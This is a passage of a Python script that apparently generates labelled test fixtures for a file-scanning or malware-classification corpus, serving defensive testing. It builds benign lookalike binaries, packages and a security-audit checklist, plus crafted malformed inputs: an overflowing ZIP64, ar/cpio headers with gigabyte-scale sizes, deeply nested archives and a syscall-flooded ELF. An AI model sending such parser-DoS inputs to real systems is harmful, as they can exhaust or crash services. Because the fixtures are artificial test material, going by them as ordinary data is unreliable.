    int main(void) { return 0; }
    """
    write_fixture(
        "w3_benign_raw_syscall_getpid_write.elf",
        compile_c_elf(c_benign_sc, strip_bin=False),
        label="benign",
        category=cat,
        tier=0,
        technique="benign_elf_raw_getpid_write_syscalls",
        description="Legitimate gcc ELF with benign raw SYS_getpid (39) and SYS_write (1) syscalls",
    )

    # 2. Benign gcc ELF with a 32 KiB compressed benign asset in .rodata (normal dynamic imports, normal sections)
    benign_doc = "".join(
        f"Section {i}: Documentation paragraph describing configuration option opt_{i:04d} = value_{i*13 % 997}.\n"
        for i in range(1800)
    ).encode("utf-8")
    comp_asset = zlib.compress(benign_doc, level=9)
    # Pad deterministically to >= 32 KiB compressed benign stream using multiple zlib streams
    while len(comp_asset) < 32768:
        extra = f"Appendix block {len(comp_asset)}: " + "".join(
            f"item_{j}_{len(comp_asset)} " for j in range(1200)
        )
        comp_asset += zlib.compress(extra.encode("utf-8"), level=9)
    comp_asset = comp_asset[:32768]
    asset_c = ",".join(str(b) for b in comp_asset)
    c_benign_asset = f"""
    #include <stdio.h>
    #include <string.h>
    #include <stdlib.h>

    static const unsigned char k_help_asset[32768] = {{ {asset_c} }};

    __attribute__((noinline, used))
    static size_t uncalled_asset_len(const char *s) {{
        if (!s) return sizeof(k_help_asset);
        return strlen(s) + (size_t)k_help_asset[0];
    }}

    int main(void) {{ return 0; }}
    """
    write_fixture(
        "w3_benign_compressed_rodata_asset.elf",
        compile_c_elf(c_benign_asset, strip_bin=False),
        label="benign",
        category=cat,
        tier=0,
        technique="benign_elf_32kib_compressed_rodata_asset",
        description="Legitimate gcc ELF embedding a 32 KiB zlib-compressed benign documentation asset in .rodata",
    )

    # 3. Legitimate .deb / ar archive with benign files
    benign_ctrl = make_tar_bytes(
        [
            ("./control", b"Package: docs-viewer\nVersion: 1.2.3\nArchitecture: all\nDescription: Benign documentation viewer\n"),
        ]
    )
    benign_data = make_tar_bytes(
        [
            ("./usr/share/doc/docs-viewer/README.txt", b"Docs Viewer v1.2.3\nRun `docs-viewer --help` to view local manuals.\n"),
            ("./usr/bin/docs-viewer", b"#!/bin/sh\necho 'Docs Viewer v1.2.3'\n"),
        ]
    )
    benign_deb = make_ar_bytes(
        [
            ("debian-binary", b"2.0\n"),
            ("control.tar.gz", gzip.compress(benign_ctrl)),
            ("data.tar.gz", gzip.compress(benign_data)),
        ]
    )
    write_fixture(
        "w3_benign_pkg.deb",
        benign_deb,
        label="benign",
        category=cat,
        tier=0,
        technique="benign_deb_ar_archive",
        description="Legitimate Debian .deb (ar) archive containing benign control metadata and documentation",
    )

    # 4. Legitimate pyproject.toml using setuptools.build_meta and local backend-path = ["_build"]
    benign_pyproject = """[build-system]
requires = ["setuptools>=68.0", "wheel"]
build-backend = "setuptools.build_meta"
backend-path = ["_build"]

[project]
name = "clean-metrics-lib"
version = "1.4.0"
description = "Benign structured telemetry formatting helpers"
requires-python = ">=3.10"

[tool.setuptools.packages.find]
where = ["src"]
"""
    write_fixture(
        "w3_benign_pypkg/pyproject.toml",
        benign_pyproject,
        label="benign",
        category=cat,
        tier=0,
        technique="benign_pyproject_setuptools_backend_path",
        description="Legitimate pyproject.toml using standard setuptools.build_meta with local backend-path",
    )

    # 5. Legitimate defensive security documentation SECURITY_AUDIT.md
    sec_audit_md = """# Linux Runtime Security Audit Guide

## Overview
This document summarizes static hardening checks performed during quarterly infrastructure audits.

## Checklist of High-Risk Mechanisms to Audit
1. **Dynamic Linker Hardening**: Verify that production service units do not expose untrusted
   `LD_AUDIT` or preload paths, and confirm that audit libraries are restricted to root-owned directories.
2. **In-Memory Execution Controls**: Review seccomp profiles for unexpected `memfd_create` calls
   in unprivileged containers that do not require anonymous file descriptors.
3. **Installer Supply-Chain Hygiene**: Never instruct engineers to run `curl | bash` install commands
   from unverified third-party mirrors; pin SHA-256 digests and verify GPG signatures instead.
4. **Script Safety**: Avoid dynamic `eval` constructs in CI helper scripts and prefer explicit
   argument arrays when invoking subprocesses.
"""
    write_fixture(
        "SECURITY_AUDIT.md",
        sec_audit_md,
        label="benign",
        category=cat,
        tier=0,
        technique="benign_security_audit_markdown_prose",
        description="Legitimate defensive SECURITY_AUDIT.md mentioning LD_AUDIT, memfd_create, curl | bash, and eval in prose",
    )

    # 6. Legitimate Go-style benign CLI ELF with net/http + os/exec (NO credential paths!)
    c_benign_go = """
    static const char k_go_cli[] =
        "Go buildinf:\\0"
        "net/http\\0"
        "os/exec\\0"
        "flag.Parse\\0"
        "https://status.test/v1/health\\0"
        "usage: healthcli --endpoint https://status.test/v1/health\\0";

    __attribute__((noinline, used))
    static const char *uncalled_keep_go(void) { return k_go_cli; }

    int main(void) { return 0; }
    """
    write_fixture(
        "w3_benign_go_cli_net_exec.elf",
        compile_c_elf(c_benign_go, strip_bin=False),
        label="benign",
        category=cat,
        tier=0,
        technique="benign_go_cli_net_http_os_exec_no_creds",
        description="Legitimate Go-style CLI ELF with net/http and os/exec markers and zero credential paths",
    )


# ===========================================================================
# 6. Parser-DoS & Corner-Case Fuzz Fixtures (4 fixtures)
# ===========================================================================
def build_fuzz_dos() -> None:
    cat = "wave3_dos_fuzz"

    # 1. Crafted ZIP64 overflow extra field (0xFFFFFFFF sentinels + 0xFFFFFFFFFFFFFFFF sizes + truncated extra)
    fname = b"overflow.bin"
    payload = b"ABCD" * 8
    # Extra field claims tag 0x0001 with length 24, followed by huge u64 values and a malformed extra claiming 65000 bytes
    z64_extra = (
        struct.pack("<HHQQQ", 0x0001, 24, 0xFFFFFFFFFFFFFFFF, 0xFFFFFFFFFFFFFFFF, 0xFFFFFFFFFFFFFF00)
        + struct.pack("<HH", 0x9999, 65000)
        + b"\x00" * 4
    )
    lfh = (
        struct.pack(
            "<4sHHHHHIIIHH",
            b"PK\x03\x04", 45, 0, 0, 0, 0, zlib.crc32(payload) & 0xFFFFFFFF,
            0xFFFFFFFF, 0xFFFFFFFF, len(fname), len(z64_extra),
        )
        + fname
        + z64_extra
        + payload
    )
    cd_off = len(lfh)
    cdh = (
        struct.pack(
            "<4sHHHHHHIIIHHHHHII",
            b"PK\x01\x02", 45, 45, 0, 0, 0, 0, zlib.crc32(payload) & 0xFFFFFFFF,
            0xFFFFFFFF, 0xFFFFFFFF, len(fname), len(z64_extra), 0, 0, 0, 0, 0,
        )
        + fname
        + z64_extra
    )
    eocd = struct.pack(
        "<4sHHHHIIH",
        b"PK\x05\x06", 0, 0, 1, 1, len(cdh), cd_off, 0,
    )
    write_fixture(
        "w3_fuzz_zip64_overflow_extra.zip",
        lfh + cdh + eocd,
        label="fuzz",
        category=cat,
        tier=0,
        technique="fuzz_zip64_overflow_extra_field",
        description="Crafted ZIP with 0xFFFFFFFF sentinels and overflowing 0x0001 ZIP64 + oversized extra fields",
    )

    # 2. Huge ar / cpio header sizes (astronomical declared lengths with truncated bodies)
    huge_ar_hdr = (
        b"!<arch>\n"
        + b"huge_member.bin "
        + b"1700000000  "
        + b"0     "
        + b"0     "
        + b"100644  "
        + b"9999999999"
        + b"`\n"
    )
    huge_cpio_hdr = (
        b"070701"
        b"00000001"
        b"000081A4"
        b"00000000"
        b"00000000"
        b"00000001"
        b"00000000"
        b"FFFFFFFF"  # 4 GiB filesize
        b"00000000"
        b"00000000"
        b"00000000"
        b"00000000"
        b"FFFFFFFF"  # 4 GiB namesize
        b"00000000"
        b"truncated_name\x00"
    )
    write_fixture(
        "w3_fuzz_ar_cpio_huge_sizes.ar",
        huge_ar_hdr + huge_cpio_hdr + (b"\x00" * 64),
        label="fuzz",
        category=cat,
        tier=0,
        technique="fuzz_ar_cpio_huge_declared_sizes",
        description="Malformed ar + cpio hybrid declaring multi-gigabyte member/name sizes in truncated headers",
    )

    # 3. Deeply nested TAR-in-GZIP-in-ZIP (12 alternating container layers)
    blob = b"benign_inner_leaf_payload\n"
    for layer in range(12):
        rem = layer % 3
        if rem == 0:
            blob = make_tar_bytes([(f"layer_{layer}.bin", blob)])
        elif rem == 1:
            blob = gzip.compress(blob, compresslevel=6)
        else:
            blob = make_zip_bytes([(f"layer_{layer}.gz", blob)])
    write_fixture(
        "w3_fuzz_nested_tar_in_gz_in_zip.zip",
        blob,
        label="fuzz",
        category=cat,
        tier=0,
        technique="fuzz_deeply_nested_tar_gz_zip_12",
        description="12-layer alternating TAR-in-GZIP-in-ZIP container testing recursion depth caps",
    )

    # 4. 2 MiB ELF binary full of `0f 05` syscall bytes (~1,048,576 syscall sites!)
    syscall_flood = b"\x0f\x05" * (1024 * 1024)  # 2 MiB exact
    seg_len = 64 + 56 + len(syscall_flood)
    ehdr_f = struct.pack(
        "<4sBBBBB7sHHIQQQIHHHHHH",
        b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
        2, 62, 1, 0x400078, 64, 0, 0, 64, 56, 1, 64, 0, 0,
    )
    phdr_f = struct.pack(
        "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, seg_len, seg_len, 0x1000
    )
    write_fixture(
        "w3_fuzz_2mib_syscall_storm.elf",
        ehdr_f + phdr_f + syscall_flood,
        label="fuzz",
        category=cat,
        tier=0,
        technique="fuzz_elf_2mib_syscall_opcode_flood",
        description="2 MiB ELF64 executable segment packed solid with 1,048,576 x86-64 `0f 05` syscall instructions",
    )


def main() -> None:
    for d in (RED_W3, BENIGN_W3):
        if d.exists():
            shutil.rmtree(d)
        d.mkdir(parents=True, exist_ok=True)

    build_binary_morphology()
    build_exotic_containers()
    build_exotic_languages_lotl()
    build_unknown_structural()
    build_benign_lookalikes()
    build_fuzz_dos()

    by_cat: dict[str, int] = {}
    counts = {"total": len(ENTRIES), "malicious_synth": 0, "benign": 0, "fuzz": 0, "by_category": by_cat}
    for e in ENTRIES:
        counts[e["label"]] = counts.get(e["label"], 0) + 1
        by_cat[e["category"]] = by_cat.get(e["category"], 0) + 1

    manifest = {
        "generated_utc": "2026-12-18T08:25:00Z",
        "wave": 3,
        "safety_note": "100% inert benign synthetic fixtures; RFC 5737/.test only; never executed.",
        "counts": counts,
        "entries": ENTRIES,
    }
    MANIFEST_W3.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    print(f"Generated Wave 3 corpus: {counts}")


if __name__ == "__main__":
    main()
